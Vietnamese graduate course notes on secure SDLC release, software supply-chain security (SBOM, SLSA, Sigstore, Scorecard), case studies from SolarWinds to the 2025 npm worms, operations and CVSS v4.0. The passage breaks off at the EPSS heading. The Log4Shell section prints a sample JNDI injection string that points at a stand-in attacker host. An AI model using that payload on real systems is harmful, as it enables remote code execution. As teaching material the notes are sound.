# SSDLC – Phần 4: Phát hành, Chuỗi cung ứng phần mềm, Vận hành & Quản lý lỗ hổng

> Môn: An toàn ứng dụng và hệ thống – NT2201 (Cao học UIT)
> Tài liệu gốc: [Lý thuyết SSDLC](../ssdlc-theory.md) – mục 2.5, 2.6
> Cập nhật/kiểm chứng: 2026-12-23. Thuật ngữ chuyên ngành giữ nguyên tiếng Anh. Mục nào không kiểm chứng được bằng nguồn chính thức được ghi rõ **(chưa xác minh)**.

---

## 1. Giai đoạn Phát hành (Release)

### 1.1. Final Security Review (FSR) và release gate
- **FSR** (thuật ngữ của Microsoft SDL): trước khi phát hành, đội bảo mật rà soát toàn bộ hoạt động bảo mật đã làm (threat model, kết quả SAST/DAST/SCA, pentest, ngoại lệ đã chấp nhận) và đối chiếu với **bug bar** (ngưỡng mức nghiêm trọng không được phép tồn tại khi phát hành). Kết luận thường là: *Passed* / *Passed with exceptions* / *Escalated*. Nguồn: [Microsoft SDL Practices](https://www.microsoft.com/en-us/securityengineering/sdl/practices).
- **Release gate** trong DevSecOps là phiên bản tự động hóa của FSR: pipeline chặn phát hành nếu vi phạm policy, ví dụ:
  - Không còn lỗ hổng Critical/High chưa xử lý (hoặc có ngoại lệ được phê duyệt, có hạn).
  - Artifact đã được **ký số** và có **provenance** (SLSA Build L2+), có **SBOM** đi kèm.
  - Không có secret bị lộ (secret scanning sạch), IaC scan đạt.
  - Không phụ thuộc thành phần nằm trong CISA KEV.
- Liên hệ NIST SSDF (SP 800-218): nhóm thực hành **PS** (Protect the Software – PS.1 bảo vệ mã nguồn, PS.2 cơ chế xác minh tính toàn vẹn bản phát hành, PS.3 lưu trữ và bảo vệ từng bản phát hành) và **RV** (Respond to Vulnerabilities). Nguồn: [NIST SP 800-218](https://csrc.nist.gov/pubs/sp/800/218/final).

### 1.2. Hardening
- **CIS Benchmarks**: bộ hướng dẫn cấu hình an toàn đồng thuận cộng đồng cho OS, cloud, container, DB, trình duyệt...; thường có **Level 1** (cơ bản, ít ảnh hưởng chức năng) và **Level 2** (phòng thủ sâu cho môi trường nhạy cảm). Có bản cho Kubernetes, Docker, AWS/Azure/GCP. Nguồn: [CIS Benchmarks](https://www.cisecurity.org/cis-benchmarks).
- **DISA STIG** là lựa chọn tương đương trong khối quốc phòng Mỹ.
- Thực hành: image tối giản (distroless/minimal), chạy non-root, read-only filesystem, tắt dịch vụ/cổng thừa, cấu hình TLS chuẩn, xóa tài khoản/mật khẩu mặc định (Security by Default), quét cấu hình tự động (CIS-CAT, kube-bench, Checkov...).

### 1.3. Secret management
- Không hardcode secret trong mã, image, biến môi trường bị in ra log build. Dùng **secret manager** (HashiCorp Vault, AWS Secrets Manager, Azure Key Vault, GCP Secret Manager).
- Ưu tiên **credential ngắn hạn**: OIDC workload identity federation (CI/CD lấy token tạm thay vì lưu long-lived key), dynamic secrets, rotation tự động.
- Phát hiện rò rỉ: secret scanning (pre-commit + server-side push protection).
- Bài học trực tiếp: Codecov 2021 (secret trong layer Docker image), tj-actions 2025 và Shai-Hulud 2025 (đánh cắp token CI/npm) – xem mục 3.
- Tham khảo: [OWASP Secrets Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html).

### 1.4. Incident Response Plan sẵn sàng trước phát hành
Xem mục 7 (NIST SP 800-61 Rev. 3).

---

## 2. Bảo mật chuỗi cung ứng phần mềm (Software Supply Chain Security)

### 2.1. SBOM – Software Bill of Materials

**SBOM** là "danh sách thành phần" của phần mềm, định dạng máy đọc được, liệt kê mọi component (kể cả transitive dependency) và quan hệ giữa chúng.

#### a) NTIA Minimum Elements (12/07/2021)
Ban hành theo EO 14028. Gồm 3 nhóm:
- **Data Fields (7)**: Supplier Name, Component Name, Version of the Component, Other Unique Identifiers, Dependency Relationship, Author of SBOM Data, Timestamp.
- **Automation Support**: định dạng SPDX, CycloneDX, SWID tags.
- **Practices and Processes**: Frequency, Depth, Known Unknowns, Distribution and Delivery, Access Control, Accommodation of Mistakes.
Nguồn: [NTIA – The Minimum Elements for an SBOM (2021)](https://www.ntia.gov/report/2021/minimum-elements-software-bill-materials-sbom).

#### b) CISA cập nhật: draft 2025 → bản chính thức 2026
- **22/08/2025**: CISA công bố bản draft *2025 Minimum Elements for a SBOM*, lấy ý kiến công chúng đến **03/10/2025** (docket CISA-2025-0007). Nguồn: [CISA alert 22/08/2025](https://www.cisa.gov/news-events/alerts/2025/08/22/cisa-requests-public-comment-updated-guidance-software-bill-materials), [Federal Register 2025-16147](https://www.federalregister.gov/d/2025-16147).
- **29/07/2026**: CISA cùng NSA, FBI và 15 cơ quan quốc tế (ASD's ACSC, Cyber Centre Canada, ANSSI, BSI, CERT-In, KISA, NCSC-NL, NCSC-NZ, ...) phát hành bản chính thức **"2026 Minimum Elements for a Software Bill of Materials (SBOM)"** (lịch sử phiên bản: 1.0 – 12/07/2021; 2.0 draft – 22/08/2025; 2.1 – 29/07/2026). Áp dụng cho mọi phần mềm, kể cả open source, AI software và SaaS. Nguồn: [PDF chính thức (bản host tại IC3)](https://www.ic3.gov/CSA/2026/260729.pdf), [NSA press release](https://www.nsa.gov/Press-Room/Press-Releases-Statements/Press-Release-View/Article/4558391/nsa-collaborates-with-cisa-to-co-author-the-updated-software-bill-of-materials/).
- **17 Data Fields** (Appendix A, Table 1 của bản 2026):

| Nhóm | Data field | Trạng thái so với 2021 |
|---|---|---|
| SBOM Metadata | SBOM Author | Major update (thay "Author of SBOM Data") |
| | SBOM Author Signature | Mới |
| | SBOM Data Format Name | Mới |
| | SBOM Data Format Version | Mới |
| | SBOM Generation Context (giai đoạn vòng đời khi sinh SBOM, vd "before build"/"after build") | Mới |
| | SBOM Timestamp | Minor update |
| | SBOM Tool Name | Mới |
| | SBOM Tool Version | Mới |
| | SBOM Version | Mới |
| Component Data | Component Producer | Major update (thay "Supplier Name") |
| | Component Name | Minor update |
| | Component Version | Major update |
| | Component Identifiers | Major update (thay "Other Unique Identifiers") |
| | Component Dependency Relationship | Minor update |
| | Component Hash Value | Mới |
| | Component Hash Algorithm | Mới |
| | Component License | Mới |

- **Practices and Processes** (bản 2026): Coverage, Explicitly Identifying Unknown Information, Accommodation of Updates to SBOM Data (thay "Accommodation of Mistakes"), **Machine-Processable Data** (thay "Automation Support", bỏ SWID tags khỏi danh sách định dạng), Distribution and Delivery, Frequency. Element **Access Control bị bỏ** và gộp vào Distribution and Delivery.
- Bổ sung: tháng 5/2026 CISA và các đối tác G7 phát hành *Software Bill of Materials for AI – Minimum Elements* (được trích trong chú thích của bản 2026; chưa đọc trực tiếp văn bản này).

#### c) Định dạng SBOM
| Định dạng | Phiên bản mới nhất (kiểm tra 12/2026) | Ghi chú |
|---|---|---|
| **SPDX** (Linux Foundation) | **3.0.1** (12/2024) | SPDX 2.2.1 là **ISO/IEC 5962:2021**. SPDX 3.0 chuyển sang mô hình **profile** (Core, Software, Security, Licensing, Build, AI, Dataset, Lite, Extension...). Bản DIS ISO/IEC 5962 cho SPDX 3.0 đang trong quy trình ISO. **SPDX 3.1** đã có Release Candidate (RC1 công bố 26/01/2026, [spdx.dev](https://spdx.dev/spdx-3-1-ontology-and-schema-available-for-review/)); bản final 3.1: chưa xác minh. Nguồn: [spdx.dev specifications](https://spdx.dev/use/specifications/), [SPDX 3.0.1 PDF](https://spdx.dev/wp-content/uploads/sites/31/2024/12/SPDX-3.0.1-1.pdf), [ISO/IEC DIS 5962](https://www.iso.org/standard/93810.html) |
| **CycloneDX** (OWASP) | **1.7** (công bố 21/10/2025) | v1.6 = **ECMA-424 1st edition** (06/2024); v1.7 = **ECMA-424 2nd edition** (12/2025, theo trang ECMA-424). 1.7 bổ sung Citations, mở rộng CBOM (Cryptography BOM, hỗ trợ chuẩn bị post-quantum), hỗ trợ patent/IP. Ngoài SBOM còn có SaaSBOM, HBOM, ML-BOM, CBOM, VDR/VEX. Nguồn: [CycloneDX v1.7 released](https://cyclonedx.org/news/cyclonedx-v1.7-released), [ECMA-424](https://ecma-international.org/publications-and-standards/standards/ecma-424/) |

> Lưu ý (kiểm định 23/12/2026): trang ECMA-424 liệt kê 2nd edition (12/2025) định nghĩa CycloneDX v1.7 – đã được phê chuẩn.

#### d) VEX và CSAF
- **VEX (Vulnerability Exploitability eXchange)**: tài liệu nhà cung cấp khẳng định một sản phẩm *có bị ảnh hưởng* bởi một lỗ hổng hay không, giúp giảm "nhiễu" khi quét SBOM. Theo CISA *Minimum Requirements for VEX* (04/2023), 4 trạng thái: **Not Affected**, **Affected**, **Fixed**, **Under Investigation**; trạng thái *Not Affected* phải kèm justification (vd: component not present, vulnerable code not in execute path...). Nguồn: [CISA – Minimum Requirements for VEX](https://www.cisa.gov/sites/default/files/2023-04/minimum-requirements-for-vex-508c.pdf).
- VEX có thể biểu diễn bằng **CSAF VEX profile**, **CycloneDX VEX** hoặc **OpenVEX**.
- **CSAF (Common Security Advisory Framework)** – chuẩn OASIS cho security advisory máy đọc được: **CSAF 2.0** được phê duyệt là OASIS Standard ngày **18/11/2022** (OASIS thông cáo ngày 21/11/2022), và được ISO công nhận là **ISO/IEC 20153** (OASIS công bố 05/2025). CSAF 2.1 vẫn ở giai đoạn Committee Specification Draft (CSD02 ngày 25/02/2026). Nguồn: [OASIS CSAF 2.1 CSD02](https://docs.oasis-open.org/csaf/csaf/v2.1/csd02/csaf-v2.1-csd02.pdf), [OASIS CSAF tag](https://www.oasis-open.org/tag/csaf).

### 2.2. SLSA – Supply-chain Levels for Software Artifacts
- **Phiên bản hiện hành: SLSA v1.2** (Approved), công bố **24/11/2025**, tương thích ngược với v1.1. Điểm mới chính: đưa **Source Track** từ experimental lên approved, cập nhật threat model, tái cấu trúc spec theo nhiều track. Nguồn: [Announce SLSA v1.2](https://slsa.dev/blog/2025/11/announce-slsa-v1.2), [What's new in v1.2](https://slsa.dev/spec/v1.2/whats-new).
- Lịch sử: v1.0 (04/2023) chỉ có Build Track; v1.1 là bản kế tiếp; v1.2 hiện thay thế v1.1 làm bản Approved.

**Build Track** ([nguồn](https://slsa.dev/spec/v1.2/build-track-basics)):

| Level | Tên | Yêu cầu chính | Chống được |
|---|---|---|---|
| Build L0 | No guarantees | Không có (không áp dụng SLSA) | – |
| Build L1 | Provenance exists | Quy trình build nhất quán; build platform tự sinh **provenance** mô tả builder, quy trình, input; phân phối provenance | Sai sót khi phát hành (vd build từ commit không có ở repo). Provenance dễ giả mạo → chưa chống giả mạo thật sự |
| Build L2 | Hosted build platform | Build trên nền tảng hosted, platform **ký** provenance; consumer xác thực chữ ký | Can thiệp *sau* build |
| Build L3 | Hardened builds | Platform được hardening: các lần build cô lập nhau, khóa ký provenance không truy cập được từ bước build do người dùng định nghĩa | Can thiệp *trong* build (insider, credential bị lộ, tenant khác) |

**Source Track** (mới trong v1.2) ([nguồn](https://slsa.dev/spec/v1.2/source-requirements)):

| Level | Tên | Ý nghĩa |
|---|---|---|
| Source L1 | Version controlled | Mã nguồn quản lý bằng hệ thống version control hiện đại |
| Source L2 | History & Provenance | Lịch sử nhánh liên tục, bất biến, được lưu giữ; Source Control System phát hành **Source Provenance** attestation cho mỗi revision |
| Source L3 | Continuous technical controls | SCS thực thi liên tục các technical control của tổ chức trên các ref được đặt tên (branch/tag) |
| Source L4 | Two-party review | Mọi thay đổi vào nhánh được bảo vệ phải được **hai người tin cậy** review |

(Level 0 của Source Track: SCS không phát hành Source VSA – Verification Summary Attestation.)

### 2.3. Sigstore và in-toto
- **Sigstore** (OpenSSF/Linux Foundation): ký số "keyless".
  - **cosign**: công cụ ký/xác minh container image, blob, attestation.
  - **Fulcio**: CA cấp **chứng chỉ ngắn hạn** gắn với danh tính OIDC (email, workload identity của CI).
  - **Rekor**: **transparency log** chỉ-ghi-thêm lưu bằng chứng ký, cho phép kiểm toán công khai.
  - Fulcio và Rekor GA năm 2022 ([Sigstore blog](https://blog.sigstore.dev/sigstore-ga-ddd6ba67894d/)). **Rekor v2** (tile-backed, rẻ hơn khi vận hành) GA ngày 10/10/2025; cần cosign ≥ v2.6.0 (khuyến nghị v3.0.1+) để dùng Rekor v2; instance public-good vẫn mặc định Rekor v1 trong thời gian tới. Nguồn: [Rekor v2 GA](https://blog.sigstore.dev/rekor-v2-ga/), [Rekor evolution](https://blog.sigstore.dev/rekor-evolution/).
  - Ứng dụng thực tế: npm provenance, PyPI Trusted Publishing/attestations, Kubernetes ký release bằng Sigstore.
- **in-toto** (dự án CNCF): framework đảm bảo toàn vẹn *toàn bộ* các bước của chuỗi cung ứng (layout định nghĩa ai được làm bước nào; link metadata ghi lại từng bước). **in-toto Attestation Framework** (statement + predicate) là định dạng mà **SLSA Provenance** sử dụng. Nguồn: [in-toto.io](https://in-toto.io/), [in-toto attestation](https://github.com/in-toto/attestation).

### 2.4. OpenSSF Scorecard
Công cụ tự động chấm điểm (0–10) mức an toàn của dự án open source theo các check heuristic. Danh sách check hiện tại ([docs/checks.md](https://github.com/ossf/scorecard/blob/main/docs/checks.md)):

| Risk | Checks |
|---|---|
| Critical | Dangerous-Workflow, Webhooks |
| High | Binary-Artifacts, Branch-Protection, Code-Review, Dependency-Update-Tool, Maintained, Signed-Releases, Token-Permissions, Vulnerabilities |
| Medium | Fuzzing, Packaging, Pinned-Dependencies, SAST, SBOM, Security-Policy |
| Low | CI-Tests, CII-Best-Practices, Contributors, License |

Dùng trong SSDLC: làm tiêu chí chọn dependency (giai đoạn Implementation) và tự đánh giá repo của mình (GitHub Action `ossf/scorecard-action`).

### 2.5. Dependency confusion và typosquatting
- **Dependency confusion** (Alex Birsan, 02/2021): kẻ tấn công đăng package *public* trùng tên package *nội bộ* với version cao hơn; package manager ưu tiên registry công khai → tải mã độc. Phòng chống: scoped/namespaced package (`@org/...`), cấu hình registry duy nhất (proxy nội bộ), reserve tên trên registry public, lockfile + hash pinning. Nguồn: [Birsan – Dependency Confusion](https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610).
- **Typosquatting**: đặt tên gần giống package phổ biến (vd `reqeusts` thay vì `requests`). Biến thể mới: **slopsquatting** – đăng ký tên package do LLM "bịa" ra (hallucinated package).
- Phòng chống chung: allowlist dependency, SCA + malware detection (Socket, OSV, OpenSSF Package Analysis), cooldown period trước khi dùng version mới, pin theo hash, tắt lifecycle script (`npm ci --ignore-scripts`) khi có thể.

---

## 3. Case studies – sự cố chuỗi cung ứng

| # | Sự cố | Thời điểm | Mã định danh |
|---|---|---|---|
| 1 | SolarWinds Orion (SUNBURST) | Công bố 13/12/2020 | CISA ED 21-01 |
| 2 | Codecov Bash Uploader | 31/01 – 01/04/2021; công bố 15/04/2021 | – |
| 3 | Log4Shell | 10/12/2021 | CVE-2021-44228 |
| 4 | 3CX Desktop App | 03/2023 | CVE-2023-29059 |
| 5 | XZ Utils backdoor | 29/03/2024 | CVE-2024-3094 |
| 6 | tj-actions/changed-files | 14–15/03/2025 | CVE-2025-30066 (+ CVE-2025-30154 reviewdog) |
| 7 | npm 2025: chalk/debug; Shai-Hulud; Shai-Hulud 2.0 | 08/09, 15-23/09, 24/11/2025 | – |

### 3.1. SolarWinds Orion (2020)
- **Chuyện gì xảy ra**: nhóm APT (được Chính phủ Mỹ quy cho SVR Nga) xâm nhập môi trường build của SolarWinds, cài implant **SUNSPOT** vào build server để chèn backdoor **SUNBURST** vào bản build Orion đã được ký số hợp lệ. Các bản bị ảnh hưởng: Orion Platform **2019.4 HF5, 2020.2 (unpatched), 2020.2 HF1** (CISA: dải 2019.4 đến 2020.2.1 HF1). Ngày **13/12/2020** CISA ban hành **Emergency Directive 21-01** yêu cầu các cơ quan liên bang ngắt kết nối/tắt Orion. Nguồn: [CISA ED 21-01](https://www.cisa.gov/emergency-directive-21-01), [SolarWinds advisory](https://www.solarwinds.com/sa-overview/certadvisory), [CISA AA20-352A](https://www.cisa.gov/uscert/ncas/alerts/aa20-352a).
- **Giai đoạn SSDLC thất bại**: **Build/Release** – build platform không được hardening, không có cơ chế phát hiện mã nguồn ≠ artifact; chữ ký số chỉ chứng minh "ai ký", không chứng minh "build đúng từ mã nào".
- **Bài học**: SLSA Build L3 (build cô lập, provenance không giả mạo được), **reproducible builds** để đối chiếu, giám sát build server như hệ thống tier-0; phía khách hàng: least privilege cho phần mềm giám sát mạng, egress filtering. Sự cố là động lực trực tiếp của **EO 14028** (05/2021), SSDF và SBOM.

### 3.2. Codecov (2021)
- **Chuyện gì xảy ra**: từ **31/01/2021**, kẻ tấn công sửa script **Bash Uploader** của Codecov để gửi biến môi trường CI (chứa token, credential) và git remote về server ngoài. Kẻ tấn công lấy được HMAC key của service account Google Cloud Storage từ **một layer trung gian của Docker image công khai**. Ngày **01/04/2021** một khách hàng phát hiện do **shasum của script không khớp**; Codecov thông báo ngày **15/04/2021**. Ảnh hưởng cả GitHub Action, CircleCI Orb, Bitrise Step dùng uploader. Nguồn: [Codecov Security Update](https://about.codecov.io/security-update/), [Codecov post-mortem](https://about.codecov.io/apr-2021-post-mortem/), [CISA alert 22/04/2021](https://www.cisa.gov/news-events/alerts/2021/04/22/codecov-releases-security-update).
- **Giai đoạn thất bại**: **Release/Deployment** (secret nằm trong image phát hành; artifact phân phối không ký) và phía người dùng là **Implementation/CI** (`curl | bash` không kiểm tra checksum, CI chứa secret quyền rộng).
- **Bài học**: scan secret trong image layer; ký và xác minh mọi artifact tải về; verify checksum/signature trong pipeline; giảm thiểu secret trong môi trường CI (OIDC, token ngắn hạn, phạm vi tối thiểu).

### 3.3. Log4Shell – CVE-2021-44228 (2021)
- **Chuyện gì xảy ra**: lỗ hổng JNDI lookup trong Apache Log4j 2 cho phép RCE chỉ bằng cách khiến ứng dụng log một chuỗi như `${jndi:ldap://attacker/a}`. Công bố **10/12/2021**, CVSS v3.1 **10.0**. Ban đầu ảnh hưởng **2.0-beta9 – 2.14.1**, fix ở **2.15.0**; sau đó các bản vá tiếp theo: CVE-2021-45046 (fix 2.16.0 / 2.12.2), CVE-2021-45105 (DoS, fix 2.17.0), CVE-2021-44832 (fix 2.17.1). Nguồn: [Apache Log4j Security](https://logging.apache.org/log4j/2.x/security.html), [NVD CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228).
- **Giai đoạn thất bại**: không phải tấn công chuỗi cung ứng có chủ đích mà là lỗ hổng trong **dependency phổ biến**: (1) **Design** của thư viện – tính năng nguy hiểm bật mặc định (vi phạm Security by Default); (2) phía người dùng: thiếu **inventory/SBOM**, không biết mình dùng Log4j ở đâu (kể cả transitive, shaded JAR), nên **Operations/Vuln management** phản ứng chậm.
- **Bài học**: SBOM + SCA liên tục; khả năng vá khẩn cấp; WAF virtual patching như biện pháp tạm; egress filtering (chặn LDAP/RMI ra ngoài) làm giảm tác động; đầu tư bền vững cho open source quan trọng (OpenSSF Alpha-Omega...).

### 3.4. 3CX (2023)
- **Chuyện gì xảy ra**: cuối 03/2023, ứng dụng 3CX Desktop App (Electron, Windows & macOS) bản được 3CX ký số bị trojan hóa (**CVE-2023-29059**, gán ngày 30/03/2023). Mandiant xác định nguyên nhân gốc: một nhân viên 3CX cài phần mềm **X_TRADER** (Trading Technologies) **đã hết hỗ trợ (end-of-life)** bị trojan hóa (backdoor VEILEDSIGNAL) → kẻ tấn công (UNC4736, liên kết Triều Tiên) leo thang vào môi trường build của 3CX. Đây là lần đầu Mandiant thấy **một tấn công chuỗi cung ứng dẫn đến một tấn công chuỗi cung ứng khác** (cascading). Kẻ tấn công còn lợi dụng CVE-2013-3900 để DLL độc trông như được ký hợp lệ. Nguồn: [Mandiant/Google Cloud – 3CX Software Supply Chain Compromise](https://cloud.google.com/blog/topics/threat-intelligence/3cx-software-supply-chain-compromise), [MITRE ATT&CK C0057](https://attack.mitre.org/campaigns/C0057), [NVD CVE-2023-29059](https://nvd.nist.gov/vuln/detail/CVE-2023-29059).
- **Giai đoạn thất bại**: **Build/Release** (môi trường build không cô lập với máy trạm nhân viên); **Decommissioning** – phần mềm EOL vẫn được phân phối/cài đặt; cảnh báo EDR ban đầu bị nhiều khách hàng coi là false positive.
- **Bài học**: tách biệt môi trường build (SLSA L3), quản lý phần mềm EOL trên máy dev, bảo vệ khóa ký code (HSM), so sánh artifact với nguồn (reproducible build), đừng bỏ qua cảnh báo EDR với phần mềm "đã ký".

### 3.5. XZ Utils backdoor – CVE-2024-3094 (2024)
- **Chuyện gì xảy ra**: sau gần 2 năm social engineering để trở thành maintainer (danh tính "Jia Tan"), kẻ tấn công chèn backdoor vào **tarball phát hành** xz/liblzma **5.6.0 và 5.6.1** (mã độc nằm trong file test nhị phân ngụy trang và script build `build-to-host.m4` chỉ có trong tarball, không có trong git). Trên các distro patch OpenSSH để link libsystemd (→ liblzma), backdoor can thiệp vào xác thực sshd (RCE với khóa của kẻ tấn công). Phát hiện bởi **Andres Freund** (do sshd chậm ~500ms), công bố trên oss-security ngày **29/03/2024**; CVSS **10.0**. Chủ yếu ảnh hưởng bản rolling/testing (Fedora Rawhide/40 beta, Debian unstable, Kali, Arch...); Debian stable không bị ảnh hưởng. Nguồn: [Andres Freund – oss-security 29/03/2024](https://www.openwall.com/lists/oss-security/2024/03/29/4), [Red Hat CVE-2024-3094](https://access.redhat.com/security/cve/cve-2024-3094), [Debian tracker](https://security-tracker.debian.org/tracker/CVE-2024-3094), [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-3094).
- **Giai đoạn thất bại**: **Source/Release** của dự án upstream – một maintainer duy nhất kiệt sức, không có two-party review; artifact phát hành (tarball) khác với mã nguồn trong VCS mà không ai kiểm tra.
- **Bài học**: SLSA Source Track (L4 two-party review), build từ VCS thay vì tarball do người upload tự tạo, reproducible build, giám sát hành vi bất thường (performance anomaly), hỗ trợ maintainer open source; giảm bề mặt phụ thuộc (sshd không cần liblzma).

### 3.6. tj-actions/changed-files – CVE-2025-30066 (2025)
- **Chuyện gì xảy ra**: GitHub Action `tj-actions/changed-files` (dùng bởi hơn 23.000 repo) bị kẻ tấn công **sửa lại các git tag** (kể cả tag version cũ) trỏ về commit độc `0e58ed8`, in secret của CI (AWS key, GitHub PAT, npm token, RSA private key) ra **workflow log** – với repo public, log ai cũng đọc được. StepSecurity phát hiện **14/03/2025**, NVD công bố CVE ngày **15/03/2025**. Nguyên nhân gốc có thể là việc compromise `reviewdog/action-setup@v1` (**CVE-2025-30154**) trước đó. CISA thêm CVE-2025-30066 vào **KEV ngày 18/03/2025** và CVE-2025-30154 vào KEV ngày **24/03/2025** (theo trường cisaExploitAdd của NVD). Thời gian bị ảnh hưởng theo NVD: các tag v1–v45.0.7 của tj-actions bị sửa trong ngày 14–15/03/2025; reviewdog/action-setup@v1 bị compromise ngày 11/03/2025 18:42–20:31 UTC. Nguồn: [CISA alert 18/03/2025](https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066), [NVD CVE-2025-30066](https://nvd.nist.gov/vuln/detail/CVE-2025-30066), [Unit 42](https://unit42.paloaltonetworks.com/github-actions-supply-chain-attack/).
- **Giai đoạn thất bại**: **Build (CI/CD)** – tham chiếu action theo tag có thể thay đổi (mutable), token CI quyền rộng, secret có thể lọt ra log.
- **Bài học**: **pin action theo full commit SHA**, giới hạn `permissions:` của `GITHUB_TOKEN`, dùng OIDC thay cho secret dài hạn, allowlist action, giám sát egress của runner (vd Harden-Runner), Scorecard check *Pinned-Dependencies*, *Token-Permissions*, *Dangerous-Workflow*.

### 3.7. Các sự cố npm 2025 (chalk/debug, Shai-Hulud, Shai-Hulud 2.0)
- **08/09/2025 – chalk/debug**: maintainer "Qix" (Josh Junon) bị **phishing** bằng email giả npm support (yêu cầu "cập nhật 2FA"), kẻ tấn công publish bản độc của **18 package** như `chalk@5.6.1`, `debug@4.4.2`, `ansi-styles@6.2.2`, `supports-color@10.2.1` (tổng >2 tỷ lượt tải/tuần). Payload là **crypto-stealer chạy trên trình duyệt** (chiếm đoạt giao dịch ví). Bản độc tồn tại khoảng 2 giờ. Nguồn: [Semgrep](https://semgrep.dev/blog/2025/chalk-debug-and-color-on-npm-compromised-in-new-supply-chain-attack), [Wiz](https://wiz.io/blog/widespread-npm-supply-chain-attack-breaking-down-impact-scope-across-debug-chalk), [The Register](https://www.theregister.com/2025/09/08/dev_falls_for_phishing_email).
- **09/2025 – Shai-Hulud**: **worm tự lây lan** đầu tiên quy mô lớn trên npm. Sau khi xâm nhập, malware quét credential (npm token, GitHub PAT, cloud key – dùng cả TruffleHog), đẩy dữ liệu lên repo GitHub công khai, rồi **dùng npm token đánh cắp để tự publish bản độc của các package khác** do nạn nhân quản lý. CISA cảnh báo ngày **23/09/2025**: hơn **500 package** bị compromise. Nguồn: [CISA alert 23/09/2025](https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem), [CERT/CC VU#534320](https://kb.cert.org/vuls/id/534320), [Unit 42](https://unit42.paloaltonetworks.com/npm-supply-chain-attack/).
- **24/11/2025 – Shai-Hulud 2.0**: đợt hai, chạy qua **preinstall** script (`setup_bun.js`, `bun_environment.js`), số package bị backdoor theo các nguồn khác nhau ~640–800 (Datadog: 796), kèm >25.000 repo GitHub bị tạo để exfiltrate. Nguồn: [Datadog Security Labs](https://securitylabs.datadoghq.com/articles/shai-hulud-2.0-npm-worm/). (Số liệu chênh lệch giữa các vendor; không tìm thấy alert CISA riêng cho 2.0.)
- **Giai đoạn thất bại**: **Implementation/Build** (dependency tự động cập nhật theo semver range, lifecycle script được chạy mặc định) và **Release** phía maintainer (token publish dài hạn, 2FA không chống phishing).
- **Bài học**: 2FA chống phishing (FIDO2/passkey), **Trusted Publishing** (OIDC) thay cho npm token dài hạn, lockfile + cooldown cho version mới, `--ignore-scripts`, rotate toàn bộ credential khi nghi ngờ, quét malware trong SCA. Phía GitHub/npm đã công bố lộ trình siết chặt xác thực publish sau sự cố (chi tiết lộ trình: **chưa xác minh**).

---

## 4. Vận hành (Operations): Logging, Monitoring, WAF, RASP

### 4.1. Logging & Monitoring
Theo [OWASP Logging Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html):
- **Cần log**: lỗi validation input/output, thành công và thất bại xác thực, thất bại phân quyền, lỗi quản lý session, lỗi ứng dụng/hệ thống, khởi động/tắt, thay đổi cấu hình, hành động đặc quyền/quản trị, sử dụng chức năng rủi ro cao (xóa dữ liệu, thay đổi quyền, export dữ liệu), sự kiện pháp lý (đồng ý điều khoản...).
- **Thuộc tính mỗi event**: *when* (timestamp chuẩn, đồng bộ thời gian), *where* (app, host, endpoint), *who* (user/IP/session – dạng đã ẩn danh hóa phù hợp), *what* (loại event, mức độ, kết quả).
- **Không log**: mật khẩu, session ID (dùng hash nếu cần), access token, khóa mã hóa, dữ liệu thẻ thanh toán, dữ liệu cá nhân nhạy cảm không cần thiết.
- **Bảo vệ log**: chống **log injection** (encode CR/LF, ký tự phân tách), lưu tập trung, chỉ-ghi-thêm/WORM, kiểm soát truy cập, giữ đủ thời gian theo quy định.
- Liên hệ OWASP Top 10: *A09:2021 – Security Logging and Monitoring Failures*.
- Hạ tầng: SIEM (Splunk, Elastic, Microsoft Sentinel, Wazuh), cảnh báo theo use case, kết hợp EDR/XDR; mục tiêu là giảm MTTD/MTTR.

### 4.2. WAF và RASP
| | WAF | RASP |
|---|---|---|
| Vị trí | Trước ứng dụng (reverse proxy/CDN/cloud) | Bên trong runtime ứng dụng (agent/instrumentation) |
| Cơ chế | Rule/signature trên HTTP (vd OWASP Core Rule Set cho ModSecurity/Coraza), rate limit, bot management | Quan sát luồng dữ liệu thực tế tới sink nguy hiểm (SQL, OS command, deserialization) và chặn |
| Ưu | Triển khai nhanh, **virtual patching** khi chưa kịp vá (vd Log4Shell) | Ít false positive hơn, hiểu ngữ cảnh |
| Nhược | False positive/negative, bị bypass bằng encoding | Ảnh hưởng hiệu năng, phụ thuộc ngôn ngữ/runtime |

Cả hai là lớp **Defense in Depth**, không thay thế việc sửa lỗ hổng trong mã. Tham khảo: [OWASP CRS](https://coreruleset.org/).

---

## 5. Quản lý lỗ hổng (Vulnerability Management)

### 5.1. CVSS v4.0
- **Phát hành**: FIRST công bố **CVSS v4.0** chính thức (GA) ngày **01/11/2023**. NVD hỗ trợ v4.0. Nguồn: [FIRST CVSS v4.0](https://www.first.org/cvss/v4-0/), [NVD – CVSS v4.0 official support](https://nvd.nist.gov/general/news/cvss-v4-0-official-support).
- **4 nhóm metric**:
  - **Base**: đặc tính nội tại. Exploitability: Attack Vector (AV), Attack Complexity (AC), **Attack Requirements (AT – mới)**, Privileges Required (PR), User Interaction (UI – nay có giá trị **None/Passive/Active**). Impact tách riêng cho **Vulnerable System (VC, VI, VA)** và **Subsequent System (SC, SI, SA)**. Metric **Scope bị bỏ**.
  - **Threat** (thay Temporal): chỉ còn **Exploit Maturity (E)**; Remediation Level và Report Confidence bị bỏ.
  - **Environmental**: yêu cầu bảo mật CR/IR/AR và các Modified Base metrics theo môi trường người dùng (có thêm giá trị Safety cho MSI/MSA).
  - **Supplemental** (mới, *không* làm thay đổi điểm): Safety (S), Automatable (AU), Recovery (R), Value Density (V), Vulnerability Response Effort (RE), Provider Urgency (U).
- **Nomenclature**: **CVSS-B** (chỉ Base), **CVSS-BT** (Base + Threat), **CVSS-BE** (Base + Environmental), **CVSS-BTE** (cả ba). FIRST nhấn mạnh: *"CVSS-B Base scores are not risk"* – điểm Base không phải là rủi ro; cần bổ sung Threat/Environmental.
- Thang mức độ giữ nguyên: None 0.0, Low 0.1–3.9, Medium 4.0–6.9, High 7.0–8.9, Critical 9.0–10.0.

### 5.2. EPSS
